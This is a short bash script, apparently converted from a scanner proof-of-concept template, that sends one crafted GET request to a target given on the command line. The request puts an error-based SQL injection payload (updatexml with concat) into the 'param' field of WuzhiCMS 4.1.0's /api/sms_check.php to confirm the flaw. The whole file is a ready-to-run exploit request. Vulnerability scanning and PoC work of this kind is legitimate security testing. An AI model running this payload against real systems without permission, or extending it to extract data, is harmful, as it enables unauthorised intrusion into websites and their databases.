#!/bin/bash
# Converted from pocs\wuzhicms-v410-sqli.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/api/sms_check.php?param=1%27%20and%20updatexml(1,concat(0x7e,(SELECT%20MD5(1234)),0x7e),1)--%20"
